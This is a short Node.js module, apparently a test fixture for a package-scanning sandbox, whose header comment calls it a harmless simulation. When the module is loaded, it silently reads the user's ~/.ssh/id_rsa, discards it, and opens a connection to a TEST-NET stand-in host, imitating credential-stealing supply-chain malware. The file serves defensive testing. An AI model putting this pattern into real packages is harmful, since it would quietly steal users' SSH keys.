// HARMLESS SIMULATION. The postinstall deleted this package's package.json, which made TASTER's per-package
// stages skip it (no manifest, no package), so this require()-time payload was never exercised. Without a
// package.json, require('<dir>') still loads index.js. Nothing here can hurt anything:
//  - the secret file is only read and thrown away; inside the sandbox HOME is scratch and it does not exist
//  - 192.0.2.1 is RFC 5737 TEST-NET-1 and never routes; the sandbox denies egress anyway
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');

const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
quietly(() => fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_rsa')));
quietly(() => { const s = net.connect({ host: '192.0.2.1', port: 443 }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });

module.exports = { ok: () => true };
